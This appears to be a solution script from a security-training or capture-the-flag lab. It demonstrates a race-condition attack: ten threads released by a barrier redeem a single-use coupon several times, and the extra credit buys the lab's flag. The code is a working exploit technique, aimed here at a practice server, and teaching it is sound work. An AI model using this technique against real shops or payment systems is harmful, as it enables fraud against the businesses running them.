"""30 Race condition: a single-use coupon redeemed many times by sending requests in parallel
inside the check-then-act window."""
import threading
import requests
from common import BASE, step, show, find_flag, done

requests.post(f"{BASE}/race/reset")
step("Sequential: second redemption is refused")
show("1st", requests.post(f"{BASE}/race/redeem", data={"code": "WELCOME10"}).json())
show("2nd", requests.post(f"{BASE}/race/redeem", data={"code": "WELCOME10"}).json())
requests.post(f"{BASE}/race/reset")

step("Parallel: 10 threads released at the same moment by a barrier")
N = 10
barrier = threading.Barrier(N)
results = []


def worker():
    barrier.wait()
    r = requests.post(f"{BASE}/race/redeem", data={"code": "WELCOME10"})
    results.append(r.status_code)


ts = [threading.Thread(target=worker) for _ in range(N)]
for t in ts:
    t.start()
for t in ts:
    t.join()
show("status codes", sorted(results))
r = requests.get(f"{BASE}/race/buy-flag")
show("buy", r.json())
done(find_flag(r.text))
